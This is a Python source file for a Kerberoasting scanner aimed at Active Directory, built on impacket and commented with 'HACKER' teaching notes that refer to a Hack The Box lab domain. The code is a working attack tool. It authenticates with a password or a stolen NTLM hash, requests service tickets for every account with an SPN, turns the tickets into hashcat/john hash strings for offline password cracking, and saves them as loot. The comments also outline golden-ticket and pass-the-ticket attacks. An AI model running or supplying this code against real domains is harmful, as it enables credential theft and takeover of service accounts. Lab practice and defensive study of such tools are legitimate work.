"""
Native Python Kerberos implementation using impacket
HACKER: Kerberos attacks are core to AD pentesting
- Kerberoasting: Request TGS ticket for service account and crack offline
- ASREPRoasting: Request AS-REP for accounts without pre-auth
- Golden/Silver tickets: Forge tickets for persistence

"""
#HACKER: Impackets kerberos library - same code that powers GetUserSPNs.py
#These are the core functions for kerberos authentication and ticket manipulation
from impacket.krb5.kerberosv5 import getKerberosTGS, getKerberosTGT
    #CODING: getKerberosTGS - Request Ticket Granting Service ticket (services ticket from TGS)
    #        getKerberosTGT - Request Ticket Granting Ticket (Master ticket from AS)

#HACKER: Kerberos protocol constants and encryption types 
from impacket.krb5 import constants
    #CODING: Contains encryption type constants (RC4, AES128, AES256)
    #        Principal name types (NT_PRINCIPAL, NT_SRV_INST, etc)
    #        Message type constants (AS-REQ, AS-REP, TGS-REQ, TGS-REP)
    #        These constants match kerberos RFC 4120 specification

#HACKER: Kerberos data types for building/parsing messages
from impacket.krb5.types import Principal, KerberosTime, Ticket
"""
    CODING: Principal - Requests a kerberos principal (user@DOMAIN or service/host@DOMAIN)
            KerberosTime - Kerberos Timestamp format (used for ticket validity periods)
            Ticket - Represents a Kerberos ticket Object (TGT or TGS)
"""

#HACKER: ASN.1 encoding/decoding for kerberos messages
from impacket.krb5.asn1 import AS_REP, AS_REQ, TGS_REP, seq_set, seq_set_iter
"""
    CODING: AS_REP - Parse Authentication Service Response (contains TGT)
            TGS_REQ - Build Ticket Granting Service Request (request service ticket)
            TGS_REP - Parse Ticket Granting Service Response (contains the service ticket)
            seq_set/seq_set_iter - Utilities for manipulating ASN.1 sequences
    HACKER: ASN.1 is the binary encoding format for kerberos messages
            Meaning, all kerberos tickets and messages are ASN.1 encoding

"""

#HACKER: Credential cache manipulation (like /tmp/krb5cc_* files on linux)
from impacket.krb5.ccache import CCache
"""
    CODING: CCache - read/write kerberos credential cache files
            These are the files that store your Kerberos tickets
            FORMAT: ccache (MIT Kerberos format)
    HACKER: Useful for
            - Saving retrieved tickets to disk
            - Loading stolen tickets for Pass-The-Ticket attacks
            - Exporting tickets for use with other tools (kinit, klist, etc)

"""

#HACKER: User Account Control Flags from SAMR (used for ASREPRoasting)
from impacket.dcerpc.v5.samr import UF_DONT_REQUIRE_PREAUTH
"""
    CODING: UF_DONT_REQUIRE_PREAUTH - User doesnt require kerberos pre-authentication
            This is the flag that makes accounts ASREPRoastable
            Value: 0x400000 (bit 22 in userAccountControl)
    HACKER: Used to query AD for:
            - Users with SPNs (Kerberoastable accounts)
            - Users with UF_DONT_REQUIRE_PREAUTH (ASREPRoastable accounts)
            - Group Membership, ACLs, etc

"""

#HACKER: ASN.1 encoding and decoding for kerberos messages
from pyasn1.codec.der import decoder, encoder
"""
    CODING: AS_REP - Parse Authentication Service Response (contains TGT)
            TGS_REQ - Build Ticket Granting Service Request (request service ticket)
            TGS_REP - Parse Ticket Granting Service Response (contains the service ticket)
            seq_set/seq_set_iter - Utilities for manipulating ASN.1 sequences
            decoder - ASN.1 decoder from pyasn1 (decodes raw bytes into Python objects)
    HACKER: ASN.1 is the binary encoding format for kerberos messages
            Meaning, all kerberos tickets and messages are ASN.1 encoded
"""

#CODING: standard and custom libraries for date/time, file operations
from Modules.colors import error, success, info, vuln, warning, pwned
from binascii import hexlify
import datetime
import os
import traceback


class KerberosScanner:
    """
    Native Python Kerberos Attack Implementation

    HACKER: Kerberos is the authentication protocol for AD
    Key attack include:
    1. Kerberoasting: Request TGS for service accounts, crack offline
    2. ASREPRoasting: Request AS-REP for accounts without pre-auth
    3. Pass-The-Ticket: Use stolen tickets for authentication
    4. Overpass-The-Hash: Use NTLM hash to get kerberos tickets

    #CODING: We use impackets kerberos library (same as GetUserSPNs.py)
    This is pure python - no external tools needed
    """

    def __init__(self, target, domain, username='', password='', nthash=''):
        """
        Initialize Kerberos Scanner

        HACKER: Kerberos needs the following
        - Domain Name: (e.g., fluffy.htb)
        - DC IP address
        - Valid credenitals (username/password or NTLM hash)

        Args:
        target: Target Object with IP, HOSTNAME, DOMAIN info
        domain: Domain Name
        username: Domain username (optional if doing unauthenticated attacks)
        password: Password (optional if using HASH)
        nthash: NTLM hash (optional is using password)
        """

        self.target = target
        self.domain = domain
        self.username = username
        self.password = password
        self.nthash = nthash

        #HACKER: use domain controller as KDC (Key Distribution Center)
        #The DC handles all Kerberos ticket requests
        self.dc_ip = target.ip

        #CODING: Store retrieved tickets and hashes
        self.tickets = [] #list of (username, ticket_hash) tuples
        self.tgt = None   #Ticket Granting Ticket (for authenticated attacks)

        print(info(f"[KERBEROS] Initialized for domain: {self.domain}"))
        print(info(f"[KERBEROS] Domain Controller: {self.dc_ip}"))

        if username:
            print(info(f"[KERBEROS] Authenticating as: {username}"))

    def _format_rc4_hash(self, username, domain, spn, ticket):
        """
        Format RC4-HMAC ticket hash for hashcat/john

        HACKER: RC4 hash format (most common in older AD environments)
        FORMAT example: $krb5tgs$23$*username$realm$spn*$checksum$encrypted_data

        HASHCAT MODE: 13100: Kerberos 5 TGS-REP etype 23 (RC4)
        JOHN format: krb5tgs

        CODING: We need to extract two parts from the ticket:
        1. First 16 bytes = checksum (for hash validation)
        2. Remaining bytes = encrypted portion (what we crack)

        Args:
            username: Target Username
            domain: domain name
            spn: Service Principal Name
            ticket: Ticket object from TGS-REP

        Return:
            Formatted hash string ready for hashcat/john
        """
        #CODING: Extract the encypted portion of ticket
        #this is the data encrypted with the user's password
        encTicketPart = ticket['enc-part']['cipher']

        #HACKER: pyasn1 returns OctetString Objects, not raw bytes
        #we need to convert it to bytes using .asOctets() method
        encTicketPart = bytes(encTicketPart)

        #HACKER: RC4 ticket Structure
        #   - First 16 bytes: HMAC checksum (used to verify decryption)
        #   - Remaining bytes: Encrypted ticket data
        #
        #We need both parts for cracking
        #1. Checksum tells us if we guessed the right password
        #2. Encrypted data is what we decrypt with guessed password

        #CODING: split ticket into checksum and encrypted data
        checksum = encTicketPart[:16]       #first 16 bytes
        encrypted_data = encTicketPart[16:] #Rest of the ticket

        #HACKER: Build hash string in hashcat format
        #Format: $krb5tgs$23$*user$realm$spn*$checksum$encrypted
        hash_string = (
            f"$krb5tgs$23$*{username}${domain.upper()}${spn}*$"
            f"{hexlify(checksum).decode()}$"
            f"{hexlify(encrypted_data).decode()}"
        )
        return hash_string
    
    def _format_aes128_hash(self, username, domain, spn, ticket):
        """
        Format AES128 ticket hash for hashcat

        HACKER: AES128-CTS-HMAC-SHA1-96 format (etypes 17)
        More secure than RC4 but slower to crack

        Hashcat mode 19600: Kerberos 5 TGS-REP etype 17 (AES128-CTS-HMAC-SHA1-96)

        CODING: AES Tickets don't split checksum like RC4 
        The entire encrypted portion is passed to hashcat 

        args:
            username: Target username
            domain: Domain Name
            spn: Service Principal Name
            ticket: Ticket object from TGS-REP

        return:
            Formatted hash string for hashcat mode 19600
        """

        #CODING: Extract the entire encrypted ticket
        encTicketPart = ticket['enc-part']['cipher']

        #HACKER: Convert pyasn1 OctetString to raw bytes
        encTicketPart = bytes(encTicketPart)

        #HACKER: AES128 Hash format is simplier than RC4
        #Format: $krb5tgs$17$*user$realm$spn*$encrypted_data
        #No seperate checksum field - its embedded in the encrypted data
        hash_string = (
            f"$krb5tgs$17$*{username}${domain.upper()}${spn}*$"
            f"{hexlify(encTicketPart).decode()}"
        )

        return hash_string
    
    def _format_aes256_hash(self, username, domain, spn, ticket):
        """
        Format AES256 ticket hash for hashcat

        HACKER: AES256-CTS-HMAC-SHA1-96 format (etype 18)
        Strongest encryption - take the longest to crack
        Modern AD environments typically use AES256 by default

        Hashcat Mode: 19700: Kerberos 5 TGS-REP etype 18 (AES256-CTS-HMAC-SHA1-96)

        CODING: Same format as AES128, Just different encryption strength

        Args:
            username: Target username
            domain: Domain Name
            spn: Service Principal Name
            ticket: Ticket object from TGS-REP

        Returns: formatted hash string for hashcat mode 19700
        
        """
        #CODING: extract entire encrypted ticket
        encTicketPart = ticket['enc-part']['cipher']

        #HACKER: Convert pyasn1 OctetString to raw bytes
        encTicketPart = bytes(encTicketPart)

        #HACKER: AES256 hash format (same structure as AES128, different etypes)
        #Format: $krb5tgs$18$*user$realm$spn*$encrypted_data
        hash_string = (
            f"$krb5tgs$18$*{username}${domain.upper()}${spn}*$"
            f"{hexlify(encTicketPart).decode()}"
        )
        
        return hash_string
    
    def _etype_name(self, etype):
        """
        Convert encryption type number to human-readable name
        
        HACKER: Kerberos supports multiple encryption types
        Each has different security/performance characteristics:
        - DES: Weak, deprecated, fast to crack
        - RC4: Medium strength, common in older AD
        - AES128: Strong, good performance
        - AES256: Strongest, slower performance
        
        CODING: Maps etype numbers to their RFC names
        
        Args:
            etype: Encryption type number from ticket
        
        Returns:
            Human-readable encryption name
        """
        etypes = {
            1: 'DES-CBC-CRC',                    # Deprecated, very weak
            3: 'DES-CBC-MD5',                    # Deprecated, very weak
            17: 'AES128-CTS-HMAC-SHA1-96',       # Modern, good balance
            18: 'AES256-CTS-HMAC-SHA1-96',       # Modern, strongest
            23: 'RC4-HMAC',                      # Legacy, common
            24: 'RC4-HMAC-EXP'                   # Export-grade RC4 (weak)
        }
        return etypes.get(etype, f'Unknown({etype})')


    def request_tgt(self):
        """
        Request a Ticket Granting Ticket (TGT) for the authenticated user

        HACKER: The TGT is the "master ticket" that lets you request other tickets
        Flow: client -> AS (Authentication Service) -> TGT
        We need a TGT before we can request TGS tickets for services

        CODING: This is step 1 of kerberos authentication
        Returns True if TGT is obtained successfully
        
        """
        if not self.username:
            print(error(f"[KERBEROS] Cannot request TGT without username"))
            return False
        
        try:
            print(info(f"[KERBEROS] Requesting TGT for {self.username}@{self.domain}..."))

            #HACKER: Create a Kerberos Principal (user indetifier)
            #FORMAT: username@DOMAIN.com (domain must be uppercase)
            userName = Principal(self.username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)

            #CODING: Request a TGT using Password or NTLM hash
            if self.password:
                #HACKER: password-based authentication (most common)
                tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(
                    clientName = userName,
                    password = self.password,
                    domain = self.domain,
                    kdcHost = self.dc_ip,
                    nthash='',
                    lmhash='',
                )
            elif self.nthash:
                #HACKER: Pass-The-Hash attack (using NTLM hash instead of password)
                #CODING: When using hash, password should be empty
                tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(
                    clientName=userName,
                    domain=self.domain,
                    nthash=self.nthash,
                    kdcHost=self.dc_ip,

                )
            else:
                print(error(f"[KERBEROS] No password or hash provided"))
                return False
            
            #CODING: Store the TGT for later use
            self.tgt = tgt
            self.cipher = cipher
            self.sessionKey = sessionKey

            print(success(f"[KERBEROS] TGT obtained successfully"))
            return True
        
        except Exception as e:
            print(error(f"[KERBEROS] Failed to get TGT: {e}"))
            traceback.print_exc()
            return False
        
    def kerberoast_user(self, target_user, target_spn=None):
        """
        Request TGS ticket for a specific user (Kerberoasting attack)

        HACKER: Kerberoasting attack flow
        1. Find user with SPN (service principal name)
        2. Request TGS ticket for that SPN
        3. TGS is encrypted with the users password (RC4 or AES)
        4. Extract the encrypted portion and crack offline with hashcat

        Why this works:
        - Service accounts often have weak passwords
        - TGS tickets are encrypted with the user hash
        - We can request TGS for any SPN without any special privilegs
        - Cracking happens offline (no account lockout risk)

        args:
        - Target_user: Username with spn (e.g., 'mssql_svc')
        - Target_spn: Specific SPN to request (e.g., 'MSSQL_SVC/sql01.domain.com:1433')
            if none, will request first SPN for user

        Return:
        - Dict with ticket hash and metadata, or None on failure
        """
        if not self.tgt:
            print(warning(f"[KERBEROS] No TGT available. Requesting TGT First"))
            if not self.request_tgt():
                return None
            
        try:
            print(info(f"[KERBEROS] Kerberoasting {target_user}..."))

            #HACKER: Create service principal for the targt SPN
            #FORMAT: SPN/hostname (e.g., MSSQL_SVC/sql01.domain.com)
            if target_spn:
                #coding: use provided SPN
                serverName = Principal(target_spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
            else:
                #HACKER: If no SPN is provided, construct from username
                #some SPNs are just the username (less common)
                serverName = Principal(target_user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)

            #CODING: Request TGS ticket for the target service
            #this is where the magic happens - we get a ticket encrypted with the targts hash
            tgs, cipher, oldSessionKey, sessionKey = getKerberosTGS(
                serverName = serverName,
                domain = self.domain,
                kdcHost = self.dc_ip,
                tgt = self.tgt,
                cipher = self.cipher,
                sessionKey = self.sessionKey
            )

            #HACKER:Decode the TGS response to extract the encrypted ticket
            #The ticket contains an encrypted portion (enc-part) that we can crack
            #CODING: Use psasn1 decoder to parse the raw TGS response bytes
            decodedTGS = decoder.decode(tgs, asn1Spec=TGS_REP())[0]

            #CODING: Extract the encrypted ticket portion
            #this is what we will crack with hashcat/john
            #HACKER: decodedTGS['ticket'] is the raw ASN.1 structure (dict like)
            #We dont convert it Ticket object here - we need the raw structure
            ticket_asn1 = decodedTGS['ticket']

            #HACKER: Get the encryption type used (RC4, AES128, AES256)
            #RC4 (etype 23) is the weakest and easiest to crack
            #AES (etype 17/18) is stronger and slower to crack
            etype = int(ticket_asn1['enc-part']['etype'])

            #CODING: Format the hash for hashcat/john
            #Different formats for different encryption types
            if etype == 23: #RC4-HMAC
                #HACKER: RC4 hash format (Hashcat mode 13100, john krb5tgs)
                #format: $krb5tgs$23$*user$realm$spn*$hash
                hash_string = self._format_rc4_hash(target_user, self.domain, target_spn or target_user, ticket_asn1)
                crack_mode = 'hashcat -m 13100 or john --format=krb5tgs'
            elif etype == 17: #AES128-CTS-HMAC-SHA1-96
                #HACKER: AES128 hash format (Hashcat mode 19600)
                hash_string = self._format_aes128_hash(target_user, self.domain, target_spn or target_user, ticket_asn1)
                crack_mode = "hashcat -m 19600"
            elif etype == 18:  # AES256-CTS-HMAC-SHA1-96
                #HACKER: AES256 hash format (Hashcat mode 19700)
                hash_string = self._format_aes256_hash(target_user, self.domain, target_spn or target_user, ticket_asn1)
                crack_mode = "hashcat -m 19700"
            else:
                print(warning(f"[KERBEROS] Unknown encryption type {etype}"))
                return None
            
            #CODING: Store ticket info
            ticket_data = {
                'username': target_user,
                'spn': target_spn or target_user,
                'hash': hash_string,
                'etype': etype,
                'crack_mode': crack_mode,
                'timestamp': datetime.datetime.now().isoformat()
            }
            
            self.tickets.append(ticket_data)
            
            print(success(f"[KERBEROS] Got TGS ticket for {target_user}!"))
            print(info(f"[KERBEROS] Encryption type: {self._etype_name(etype)}"))
            print(vuln(f"[KERBEROS] Crack with: {crack_mode}"))
            
            #HACKER: Save hash to target object using existing add_hash method
            #Your method signature: add_hash(hash_value, hash_type, hashcat_mode, description="")
            if etype == 23:  # RC4-HMAC
                hashcat_mode = "13100"
            elif etype == 17:  # AES128
                hashcat_mode = "19600"
            elif etype == 18:  # AES256
                hashcat_mode = "19700"
            else:
                hashcat_mode = "unknown"
            
            self.target.add_hash(
                hash_value=hash_string,
                hash_type="Kerberos TGS-REP",
                hashcat_mode=hashcat_mode,
                description=f"User: {target_user} | SPN: {target_spn or target_user} | Etype: {self._etype_name(etype)}"
            )
            
            return ticket_data
            
        except Exception as e:
            print(error(f"[KERBEROS] Kerberoast failed for {target_user}: {e}"))
            import traceback
            traceback.print_exc()
            return None
        
    def kerberoast_all(self, kerberoastable_users):
        """
        Kerberoast ALL found users with SPNs
        
        HACKER: Automated Kerberoasting of all service accounts
        This is what impacket-GetUserSPNs does with -request flag
        
        Args:
            kerberoastable_users: List of dicts from LDAP scan
                                 Format: [{'username': 'svc', 'spns': ['HTTP/web']}, ...]
        
        Returns:
            List of successfully retrieved ticket hashes
        """
        if not kerberoastable_users:
            print(warning("[KERBEROS] No Kerberoastable users provided"))
            return []
        
        print(info(f"[KERBEROS] Starting Kerberoast attack on {len(kerberoastable_users)} users..."))
        
        successful_tickets = []
        
        for user_info in kerberoastable_users:
            username = user_info.get('username', '')
            spns = user_info.get('spns', [])
            
            if not username:
                continue
            
            #HACKER: Skip machine accounts (end with $)
            #Machine accounts have very long random passwords (not crackable)
            if username.endswith('$'):
                print(warning(f"[KERBEROS] Skipping machine account: {username}"))
                continue
            
            #CODING: Request ticket for first SPN
            if spns:
                target_spn = spns[0]
                print(info(f"[KERBEROS] Targeting SPN: {target_spn}"))
                ticket = self.kerberoast_user(username, target_spn)
            else:
                ticket = self.kerberoast_user(username)
            
            if ticket:
                successful_tickets.append(ticket)
        
        #CODING: Save all hashes to a single file for batch cracking
        if successful_tickets:
            self._save_all_hashes(successful_tickets)
            print(pwned(f"[KERBEROS] Successfully Kerberoasted {len(successful_tickets)} accounts!"))
            print(info(f"[KERBEROS] Hashes saved to enumeration/{self.target.ip}/kerberos_tgs_hashes.txt"))
        else:
            print(warning("[KERBEROS] No tickets retrieved"))
        
        return successful_tickets
    
    def _save_all_hashes(self, tickets):
        """
        Save all Kerberoast hashes to a single file for batch cracking
        
        HACKER: Format for easy cracking:
        - One hash per line
        - Compatible with hashcat and john
        - Includes username in hash for easy identification after cracking
        
        CODING: We use target.add_hash() which automatically:
        - Saves raw hash to hashes_KERBEROS-TGS-REP.txt
        - Saves metadata to loot_log.json
        - Handles file I/O and error checking
        """
        try:
            #HACKER: Each ticket is already saved via add_hash() in kerberoast_user()
            #This method just creates a summary file with all hashes together
            
            #CODING: Build summary content
            summary_lines = []
            summary_lines.append("# Kerberos TGS Hashes - Kerberoasting Attack")
            summary_lines.append(f"# Retrieved: {datetime.datetime.now().isoformat()}")
            summary_lines.append(f"# Total: {len(tickets)} hashes")
            summary_lines.append("#")
            
            for ticket in tickets:
                etype_name = self._etype_name(ticket['etype'])
                summary_lines.append(f"# User: {ticket['username']} | SPN: {ticket['spn']} | Type: {etype_name}")
                summary_lines.append(f"# Crack: {ticket['crack_mode']}")
                summary_lines.append(ticket['hash'])
                summary_lines.append("")  # Blank line between hashes
            
            #CODING: Save summary to loot directory
            content = '\n'.join(summary_lines)
            self.target.save_loot(content, 'kerberos_tgs_summary.txt')
            
            #HACKER: Also save metadata JSON for reporting
            import json
            metadata = [
                {
                    'username': t['username'],
                    'spn': t['spn'],
                    'etype': self._etype_name(t['etype']),
                    'crack_mode': t['crack_mode'],
                    'timestamp': t['timestamp']
                }
                for t in tickets
            ]
            self.target.save_loot(json.dumps(metadata, indent=2), 'kerberos_tgs_metadata.json')
            
            print(success(f"[KERBEROS] Summary saved to kerberos_tgs_summary.txt"))
            print(info(f"[KERBEROS] Individual hashes also in hashes_KERBEROS-TGS-REP.txt"))
            
        except Exception as e:
            print(error(f"[KERBEROS] Failed to save summary: {e}"))



